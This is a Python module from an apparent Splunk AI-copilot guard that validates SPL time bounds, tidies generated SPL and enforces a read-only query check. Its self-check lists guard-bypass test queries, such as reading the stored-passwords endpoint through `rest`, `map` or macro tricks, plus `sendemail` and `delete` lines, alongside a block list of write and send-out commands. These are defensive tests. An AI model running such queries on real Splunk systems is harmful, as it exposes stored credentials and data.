_GOOD_BOUND = re.compile(r"\d+(?:\.\d+)?|\d{1,2}/\d{1,2}/\d{4}:\d{1,2}:\d{1,2}:\d{1,2}|now|[-+@].+",
                         re.IGNORECASE)


def bad_time_bound(spl: str):
    """(key, value) of the first real time modifier (_time_modifier_context)
    whose value Splunk won't take as written (ISO, a date alone, a date plus a
    time it couldn't join), else None. After splunk_time_modifiers this is what
    the rewrite left as written so it fails loudly: run_spl refuses it outright,
    on any Splunk version, with the accepted forms. A clause with its own
    timeformat= and a ```…``` comment are not judged."""
    spl = spl or ""
    ids = _clause_ids(spl)
    custom = _timeformat_clauses(spl, ids)
    for m in _BOUND_VALUE.finditer(spl):
        clause = ids[m.start()]
        if clause < 0 or clause in custom or not _time_modifier_context(spl, m.start()):
            continue
        value = m.group(2)
        bare = value[1:-1] if value.startswith('"') else value
        if not _GOOD_BOUND.fullmatch(bare):
            return m.group(1), value
    return None


# Splunk's OR / NOT operators: upper case, standalone (not state=OR, not "…OR…").
_OR = re.compile(r"(?<![\w.=])OR(?![\w.=])")
_NOT = re.compile(r"(?<![\w.=])NOT(?![\w.=])")


def or_branch_time_bound(spl: str) -> str:
    """The earliest/latest (or _index_*) key of the first real time modifier
    that sits inside a ( … ) group which is, or is nested in, an operand of an
    OR at that group's own level or a NOT-ed group, else ''. Splunk applies one
    time range per search and ignores a bound inside an OR operand or under NOT
    (10.4.1: `index=rst_wp NOT (sourcetype=proxy:web earliest=-1h)` dropped
    every proxy row; a bare top-level `a OR b earliest=-1h` applies to all, 0
    rows, right; and
    `index=rst_wp (sourcetype=cisco:asa earliest=-1h) OR (sourcetype=proxy:web)`
    returned every cisco:asa row, true -1h count 0; earliest in one branch and
    latest in the other returned everything, 571). Bounds at the clause's top
    level, or in groups joined by AND / plain adjacency, apply: `(earliest=-1h)
    (latest=now) (a OR b)` ran right. An OR inside a nested group doesn't make
    its parent an operand (`((a OR b) earliest=-1h) latest=now` is fine).
    Comments between a group and its operator are skipped; an OR right after
    an = (`state = OR`) is a value."""
    spl = spl or ""
    ids = _clause_ids(spl)
    group = [0] * len(spl)   # innermost group around each char; a paren itself sits in its parent
    parent, start, end = {0: None}, {}, {}
    stacks, n = {}, 0
    for i, ch in enumerate(spl):
        if ids[i] < 0:
            continue
        stack = stacks.setdefault(ids[i], [0])
        group[i] = stack[-1]
        if ch == "(":
            n += 1
            parent[n], start[n] = stack[-1], i
            stack.append(n)
        elif ch == ")" and len(stack) > 1:
            end[stack.pop()] = i
    def before(i):  # last char of the token before i (whitespace and comments skipped)
        i -= 1
        while i >= 0 and (spl[i].isspace() or ids[i] == -2):
            i -= 1
        return i

    def after(i):  # first char of the token from i on
        while i < len(spl) and (spl[i].isspace() or ids[i] == -2):
            i += 1
        return i

    def tokens(rx):
        return {m.start() for m in rx.finditer(spl) if ids[m.start()] >= 0
                and spl[before(m.start()):before(m.start()) + 1] != "="
                and spl[after(m.end()):after(m.end()) + 1] != "="}

    ors, nots = tokens(_OR), tokens(_NOT)

    def ignored(g):  # an OR operand or NOT-ed at its own level
        lvl, j = parent[g], before(start[g])
        if (j - 1 in ors and group[j - 1] == lvl) or (j - 2 in nots and group[j - 2] == lvl):
            return True
        if g in end:
            k = after(end[g] + 1)
            if k in ors and group[k] == lvl:
                return True
        return False

    for m in _BOUND_ANY.finditer(spl):
        i = m.start()
        if ids[i] < 0 or not _time_modifier_context(spl, i):
            continue
        g = group[i]
        while g:
            if ignored(g):
                return m.group(1).lower()
            g = parent[g]
    return ""


_MDY_TIME = re.compile(r"(\d{1,2})/(\d{1,2})/(\d{4}):(\d{1,2}):(\d{1,2}):(\d{1,2})")
# Relative bounds empty_time_window can resolve: one optional offset, one
# optional snap with one optional offset after it (-1h, -7d@d, @w1, -1d@d+3h).
# Anything else (chained offsets, unknown units, upper case) is not judged.
_REL_TIME = re.compile(r"(?:([+-])(\d*)([a-z]+))?(?:@([a-z]+\d?)(?:([+-])(\d*)([a-z]+))?)?")
_REL_UNITS = {**dict.fromkeys(("s", "sec", "secs", "second", "seconds"), "s"),
              **dict.fromkeys(("m", "min", "mins", "minute", "minutes"), "m"),
              **dict.fromkeys(("h", "hr", "hrs", "hour", "hours"), "h"),
              **dict.fromkeys(("d", "day", "days"), "d"),
              **dict.fromkeys(("w", "week", "weeks"), "w"),
              **dict.fromkeys(("mon", "month", "months"), "mon"),
              **dict.fromkeys(("q", "qtr", "qtrs", "quarter", "quarters"), "q"),
              **dict.fromkeys(("y", "yr", "yrs", "year", "years"), "y")}
_REL_SECONDS = {"s": 1, "m": 60, "h": 3600, "d": 86400, "w": 604800}


def _relative(bare):
    """now / now() / a _REL_TIME bound as [(op, arg), ...] to apply in order
    (op "shift": (count, unit); op "snap": unit), else None."""
    if bare.lower() in ("now", "now()"):
        return []
    m = _REL_TIME.fullmatch(bare)
    if not m or not bare:
        return None
    sign, n, unit, snap, sign2, n2, unit2 = m.groups()
    ops = []
    for sg, num, u in ((sign, n, unit), (sign2, n2, unit2)):
        if u is None:
            ops.append(None)
            continue
        if u not in _REL_UNITS:
            return None
        ops.append(("shift", ((-1 if sg == "-" else 1) * int(num or 1), _REL_UNITS[u])))
    if snap is not None:
        if snap in _REL_UNITS:
            snap = _REL_UNITS[snap]
        elif not re.fullmatch(r"w[0-7]", snap):
            return None
        ops.insert(1, ("snap", snap))
    return [op for op in ops if op]


def _resolve_relative(ops, now):
    """Apply _relative's ops to the aware datetime ``now``; None when a month
    step lands on a day the target month lacks (Splunk's answer unknown)."""
    import datetime as dt
    t = now
    for op, arg in ops:
        if op == "shift":
            n, unit = arg
            if unit in _REL_SECONDS:
                t += dt.timedelta(seconds=n * _REL_SECONDS[unit])
                continue
            y, mo = divmod(t.month - 1 + n * {"mon": 1, "q": 3, "y": 12}[unit], 12)
            try:
                t = t.replace(year=t.year + y, month=mo + 1)
            except ValueError:
                return None
        elif arg in ("s", "m", "h"):
            t = t.replace(microsecond=0, **{"s": {}, "m": {"second": 0},
                                            "h": {"second": 0, "minute": 0}}[arg])
        else:
            t = t.replace(hour=0, minute=0, second=0, microsecond=0)
            if arg[0] == "w":   # @w = @w0 = Sunday, @w1 Monday … @w7 Sunday
                t -= dt.timedelta(days=((t.weekday() + 1) - int(arg[1:] or 0)) % 7)
            elif arg != "d":
                t = t.replace(day=1)
                if arg == "q":
                    t = t.replace(month=(t.month - 1) // 3 * 3 + 1)
                elif arg == "y":
                    t = t.replace(month=1)
    return t


def empty_time_window(spl: str, now: float = None):
    """(earliest, latest) as written when one clause's window is certainly
    empty (earliest >= latest), else None. rc10: a date-only
    earliest=10/12/2026 latest=10/12/2026 becomes midnight..midnight, 0 events
    with no error, as are equal relative bounds (10.4.1: -60m/-1h, @d/@d,
    now/now); a reversed one (-1h/-2h) FATALs with "Invalid time bounds", so
    refusing it here only gives a clearer hint. Absolute against
    absolute is like with like: two epochs, or two m/d/Y:H:M:S (both read in
    the searching user's zone, so naive datetimes compare); epoch against m/d/Y
    is skipped (zone unknown, Splunk runs it anyway). A relative bound (or now)
    is resolved against one ``now`` for both bounds, in every UTC offset from
    -12:00 to +14:00, and the window must be empty in all of them; a day-or-
    longer step or a snap must also clear a 2h margin (DST may move it an hour,
    and an m/d/Y bound another). A bound written the same on both sides is
    empty. Anything not parsed passes. Same clause rules as bad_time_bound;
    _index_* bounds are not paired."""
    import datetime as dt
    import time

    def parse(bare):
        if re.fullmatch(r"\d+(?:\.\d+)?", bare):
            return "epoch", float(bare)
        m = _MDY_TIME.fullmatch(bare)
        if m:
            mo, d, y, h, mi, s = (int(g) for g in m.groups())
            try:
                return "mdy", dt.datetime(y, mo, d, h, mi, s)
            except ValueError:
                return None
        ops = _relative(bare)
        return None if ops is None else ("rel", ops)

    def at(bound, tz, now_dt):  # epoch seconds of a parsed bound in zone tz
        kind, v = bound
        if kind == "epoch":
            return v
        if kind == "mdy":
            return v.replace(tzinfo=tz).timestamp()
        t = _resolve_relative(v, now_dt.astimezone(tz))
        return None if t is None else t.timestamp()

    def certainly_empty(e, lt, now_ts):
        if e[0] == lt[0] and e[0] != "rel":
            return e[1] >= lt[1]
        if "rel" not in (e[0], lt[0]):
            return False
        coarse = any(b[0] == "rel" and any(op == "snap" or arg[1] not in ("s", "m", "h")
                                           for op, arg in b[1]) for b in (e, lt))
        # ponytail: by design -1d/-24h, -15m/-15m@m (margin) and -60M/-1H (not
        # parsed) pass unjudged; tightening them risks refusing a real search.
        margin = 7200 if coarse else 0
        now_dt = dt.datetime.fromtimestamp(now_ts, dt.timezone.utc)
        for minutes in range(-12 * 60, 14 * 60 + 1, 15):
            tz = dt.timezone(dt.timedelta(minutes=minutes))
            es, ls = at(e, tz, now_dt), at(lt, tz, now_dt)
            if es is None or ls is None or es - ls < margin:
                return False
        return True

    spl = spl or ""
    now = int(time.time()) if now is None else now
    ids = _clause_ids(spl)
    custom = _timeformat_clauses(spl, ids)
    bounds = {}  # clause -> {key: (value, parsed)}
    for m in _BOUND_VALUE.finditer(spl):
        clause, key = ids[m.start()], m.group(1).lower()
        if key not in ("earliest", "latest") or clause < 0 or clause in custom \
                or not _time_modifier_context(spl, m.start()):
            continue
        value = m.group(2)
        bounds.setdefault(clause, {})[key] = (value, parse(value.strip('"')))
    for pair in bounds.values():
        (ev, e), (lv, lt) = pair.get("earliest", (None, None)), pair.get("latest", (None, None))
        if not (e and lt):
            continue
        if (e[0] == lt[0] == "rel" and ev.strip('"').lower() == lv.strip('"').lower()) \
                or certainly_empty(e, lt, now):
            return ev, lv
    return None


# SPL the model hands out must run as written and, where it is only for looking,
# must not write anywhere (rc10: date-only earliest=10/01/2026 FATALs on 10.4.1;
# investigation advice suggested `| collect`).
# SPL_TIME_NOTE goes on every prompt that writes SPL; ANALYST_SPL_NOTE on those
# whose SPL is only for looking (investigate / triage / explain / platform /
# NL→SPL, whose prompt already demands read-only): detection rules, the
# optimizer (optimized_spl of the user's own search) and noise-tuning rewrites
# of a saved rule may legitimately write (collect, outputlookup), so they get
# the time rule alone. Relative times stay allowed here; an investigation's
# anchor note (copilot_time_anchor.prompt_note) bans them on its own.
SPL_TIME_NOTE = """

SPL 里写绝对时间时，earliest/latest 用 epoch 秒或带时刻、四位年份的 %m/%d/%Y:%H:%M:%S（如 10/01/2026:00:00:00；不要只写日期，不要写两位年份）；-24h@h 这类相对时间照常可用（另有告警时间说明时以它为准）。一段搜索里 earliest/latest 各只写一次：Splunk 一次搜索只用一个时间范围，重复写或分在 OR 两边都会静默查错。latest 必须晚于 earliest：针对某个事件或告警时间，写它前后的一段时间窗（如前后各几分钟或几小时），不要两边写同一个时间。"""
ANALYST_SPL_NOTE = SPL_TIME_NOTE + "给分析员的 SPL 不要写 collect、outputlookup、outputcsv、delete、sendemail、sendalert 等写入或外发命令。index、sourcetype、字段名和 lookup 名只用用户问题、告警数据、工具结果或 schema 里出现过的；用户问题里指定了 index 时用它，否则有告警时用告警所在的，否则用 schema 里的，都没有时按本任务的规则写或说明不确定；不要编 lookup 名或命令参数；写出的 SPL 必须能原样运行。"


# Advice the analyst will run: inline SPL outside backticks is tidied here
# only. Everywhere else (timeline, evidence, summaries) prose may quote a log
# line, and `latest=2026-…Z` in a quoted event must stay as the log has it.
_ADVICE_KEYS = frozenset({"recommended_actions", "recommendation", "recommendations", "next_steps",
                          "investigation", "suggestions", "follow_up", "remediation"})
# A bare `actions` key is too generic to trust: only the platform-ops reading's
# actions[].how (copilot_platform.normalize_interpretation: title / why / how)
# is advice; its `why` restates the check findings.
_ADVICE_PATHS = frozenset({("actions", "how")})


def tidy_result(obj, advice=False, parent=None):
    """Walk an LLM JSON result: SPL-valued keys (spl / search / query /
    optimized_spl, *_spl) get tidy_spl, every other string tidy_spl_in_text —
    backtick spans everywhere, the prose around them only under _ADVICE_KEYS
    and _ADVICE_PATHS (parent key, key; lists in between don't count)."""
    if isinstance(obj, dict):
        out = {}
        for k, v in obj.items():
            key = str(k).lower()
            if isinstance(v, str) and (key in _SPL_KEYS or key.endswith("_spl")):
                out[k] = tidy_spl(v)
            else:
                out[k] = tidy_result(v, advice or key in _ADVICE_KEYS or (parent, key) in _ADVICE_PATHS, key)
        return out
    if isinstance(obj, list):
        return [tidy_result(v, advice, parent) for v in obj]
    return tidy_spl_in_text(obj, prose=advice)


# SPL written straight into advice prose ("在 Splunk 中检索: index=main host=DC01 | …，确认",
# "Block it: | inputlookup a | OUTPUT d=1. Then …"): from the first `| cmd` /
# `index=` to the first CJK character, line break or English sentence break
# outside double quotes. Tuned on 44 real snippets (wp scan_spl.py, rc11).
_PROSE_SPL = re.compile(r"\|\s*[A-Za-z]|\bindex\s*(?:=|IN\s*\()", re.I)
_PROSE_END = re.compile(r"[\n\u3000-\u303f\u3400-\u9fff\uff00-\uffef]|\.\s+[A-Z]|;\s|\s+(?:to|then|for|so that)\s+[a-z]")
# A run right after an opening quote ends at its closing one (2.0.17 ES en:
# `Run 'index=* host="WS-FIN-07" earliest=-1h latest=now' to \u2026` kept `now'`).
_PROSE_QUOTES = {"'": "'", '"': '"', "\u2018": "\u2019", "\u2019": "\u2019", "\u201c": "\u201d",
                 "\u300c": "\u300d", "\u300e": "\u300f"}
# A straight closing quote is one followed by a space, punctuation (CJK and
# full-width too), an em dash, markdown `**`, `>` or the end; others open a
# value inside the SPL (host="x", eval f='a b').
_QUOTE_CLOSES = re.compile(r"[\s.,;:!?)\]>—　-〿㐀-鿿＀-￯]|\*\*|$")


def _quoted_run(run: str, close: str) -> str:
    """run cut before `close`, or "" when it never closes. Inside the SPL, a
    straight quote that opens a value pairs with the next one of its kind; one
    after `=` always opens; `\\"`, a rex class `[^"]` and o'neil's don't count."""
    inner = {'"': False, "'": False}
    for i, ch in enumerate(run):
        prev, nxt = run[i - 1:i], run[i + 1:i + 2]
        if prev in ("\\", "[", "^") or (ch == "'" and (prev + nxt).isascii() and (prev + nxt).isalpha() and len(prev + nxt) == 2):
            continue
        other_open = any(v for q, v in inner.items() if q != ch)
        if ch == close and not other_open and (ch not in inner or (
                not inner[ch] and prev != "=" and _QUOTE_CLOSES.match(run, i + 1))):
            return run[:i]
        if ch in inner and not other_open:
            inner[ch] = not inner[ch]
    return ""


def _prose_spl(prose: str) -> str:
    m = _PROSE_SPL.search(prose)
    if not m:
        return ""
    run, quoted = prose[m.start():], False
    close = _PROSE_QUOTES.get(prose[m.start() - 1:m.start()])
    run = close and _quoted_run(run, close) or run
    for i, ch in enumerate(run):
        if ch == '"':
            quoted = not quoted
        elif not quoted and _PROSE_END.match(run, i):
            run = run[:i]
            break
    return run.strip().rstrip(".,").strip()


def advice_spl(text) -> list:
    """The SPL an analyst would copy out of one advice string, as displayed
    (after tidy/unmask): [(snippet, from_prose)] — SPL-shaped backtick spans
    (tidy_spl_in_text's test), then the one SPL run in the prose around them,
    whose end is a guess (from_prose). Order kept, duplicates dropped."""
    if not isinstance(text, str):
        return []
    parts = _TICKED.split(text)
    found = [(p.strip(), False) for p in parts[1::2] if _SPL_START.match(p) or _SPL_BOUND.search(p)]
    found.append((_prose_spl(" ".join(parts[0::2])), True))
    out = {}
    for spl, prose in found:
        if spl and spl not in out:
            out[spl] = prose
    return list(out.items())


def conf_bool(value, default: bool) -> bool:
    """Parse a copilot.conf boolean. Blank/None -> default. Truthy = 1/true/yes/on
    (case-insensitive); anything else is False."""
    s = str(value if value is not None else "").strip().lower()
    if s == "":
        return default
    return s in ("1", "true", "yes", "on")


def resolve_tools_enabled(stanza: dict, feature: str = "") -> bool:
    """Master kill-switch (+ optional per-feature override) for autonomous
    tool-use, from copilot.conf [agentic]. `tools_enabled` is the master (default
    ON, so an app with no [agentic] stanza is unchanged); `tools_<feature>` (blank
    inherits master, else 0/1) overrides one feature. Pure: takes the merged
    stanza dict so it self-checks offline."""
    stanza = stanza or {}
    master = conf_bool(stanza.get("tools_enabled"), default=True)
    if feature:
        ov = str(stanza.get("tools_%s" % feature, "") or "").strip()
        if ov != "":
            return conf_bool(ov, default=master)
    return master


def session_key(token) -> str:
    """Bare Splunk session key from a splunklib Service.token. The client stores
    it as 'Splunk <key>'; splunk.rest.simpleRequest wants the raw key. Strip the
    scheme prefix if present, else return as-is."""
    tok = (token or "").strip()
    return tok[7:].strip() if tok.startswith("Splunk ") else tok


def trace_append(path, tool, ok, **extra) -> None:
    """Append one tool-call record (best-effort; never raises into a tool)."""
    if not path:
        return
    try:
        rec = {"tool": tool, "ok": bool(ok)}
        rec.update(extra)
        # No O_CREAT: append only to the 0600 file copilot_agent made. A tool
        # finishing after the turn cleaned it up must not leave an orphan
        # (records carry masked evidence rows) in the temp dir.
        fd = os.open(path, os.O_WRONLY | os.O_APPEND)
        with open(fd, "a", encoding="utf-8") as f:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
    except Exception:
        pass


def read_trace(path) -> list:
    """Read back the trace file the subprocess wrote. [] on any error."""
    out = []
    try:
        with open(path, encoding="utf-8") as f:
            for ln in f:
                ln = ln.strip()
                if not ln:
                    continue
                try:
                    out.append(json.loads(ln))
                except Exception:
                    pass
    except Exception:
        pass
    return out


def demo():
    wl = parse_indexes("Main, security ,, WinEventLog")
    assert wl == {"main", "security", "wineventlog"}, wl
    assert index_allowed("MAIN", wl) and not index_allowed("secret", wl)
    assert index_allowed("anything", set())  # empty = unrestricted

    assert spl_indexes('search index=Main sourcetype=x | stats count') == {"main"}
    assert spl_indexes('index=a OR index="b-1" | join index=c') == {"a", "b-1", "c"}
    assert spl_indexes('| tstats count where index=net by host') == {"net"}

    assert disallowed_indexes('index=main index=evil | stats count', {"main"}) == ["evil"]
    assert disallowed_indexes('index=main', {"main"}) == []
    assert disallowed_indexes('index=*', {"main"}) == ["*"]      # no blanket scan
    assert disallowed_indexes('index=x', set()) == []           # no whitelist

    # a whitelist must also stop searches that name NO index (they'd otherwise run
    # across every index the analyst can read)
    assert unscoped_search('search sourcetype=x | head 5', {"main"}) is True
    assert unscoped_search('| tstats count from datamodel=Endpoint', {"main"}) is True
    assert unscoped_search('search index=main sourcetype=x', {"main"}) is False
    assert unscoped_search('search sourcetype=x', set()) is False   # no whitelist -> no-op

    import tempfile
    fd, p = tempfile.mkstemp()
    os.close(fd)
    trace_append(p, "run_spl", True, row_count=3)
    trace_append(p, "get_fields", False, error="nope")
    trace_append("", "ignored", True)  # empty path -> no-op, no raise
    recs = read_trace(p)
    os.remove(p)
    assert len(recs) == 2 and recs[0]["tool"] == "run_spl" and recs[1]["ok"] is False, recs
    assert recs[0]["row_count"] == 3
    trace_append(p, "late", True)  # after cleanup: must not recreate the file
    assert not os.path.exists(p)

    assert conf_bool("", True) is True and conf_bool("", False) is False
    assert conf_bool("1", False) and conf_bool("YES", False) and conf_bool("on", False)
    assert not conf_bool("0", True) and not conf_bool("nope", True)
    # master default ON; per-feature override inherits when blank, else wins
    assert resolve_tools_enabled({}, "triage") is True
    assert resolve_tools_enabled({"tools_enabled": "0"}) is False
    assert resolve_tools_enabled({"tools_enabled": "0"}, "triage") is False       # inherits master
    assert resolve_tools_enabled({"tools_enabled": "0", "tools_triage": "1"}, "triage") is True
    assert resolve_tools_enabled({"tools_enabled": "1", "tools_triage": "0"}, "triage") is False
    assert resolve_tools_enabled({"tools_enabled": "1", "tools_triage": "0"}, "nl2spl") is True  # other feature unaffected

    assert session_key("Splunk abc123") == "abc123"
    assert session_key("abc123") == "abc123"
    assert session_key("  Splunk  xy ") == "xy"
    assert session_key(None) == ""

    # read-only guard: legitimate read searches pass
    for good in (
        "index=_internal | stats count by sourcetype",
        "| metadata type=sourcetypes index=_internal",
        "| tstats count where index=net by host",
        "| makeresults | eval x=1 | table x",
        "| inputlookup assets.csv | search owner=sec",
        "index=x collect_status=done | stats count",          # field named like a command
        "index=main [search index=main sourcetype=y | head 1] | stats count",  # read subsearch
    ):
        ok, why = is_read_only(good)
        assert ok, (good, why)

    # the four confirmed bypass vectors + the direct hits all refuse
    for bad in (
        "| rest /services/storage/passwords | table title",            # direct internal read
        '| makeresults | eval c="|"."rest /services/storage/passwords" | map search="$c$"',  # concat+map
        "| makeresults | eval c=`secret_macro` | map search=\"$c$\"",   # backtick macro
        "`leak_secrets`",                                              # bare macro
        "| dbxquery query=\"select 1\" connection=x",                  # external connector
        "| makeresults | fit LinearRegression y from x into app:m",    # fit ... into (writes)
        "index=x | delete",
        "index=x | outputlookup foo.csv",
        "index=x | sendemail to=a@b.com",
        "index=main [| rest /services/storage/passwords | fields title] | head 1",  # rest in subsearch
        "| crawl root=/etc",                                           # unlisted leading generator caught by deny
    ):
        ok, why = is_read_only(bad)
        assert not ok, ("should have refused", bad)

    # first-command allowlist stops a novel leading command even if not denylisted
    ok, _ = is_read_only("| someunknowngen foo=bar")
    assert not ok
    assert is_read_only("   ")[0] is False  # empty

    print("copilot_toolguard self-check OK")


if __name__ == "__main__":
    demo()
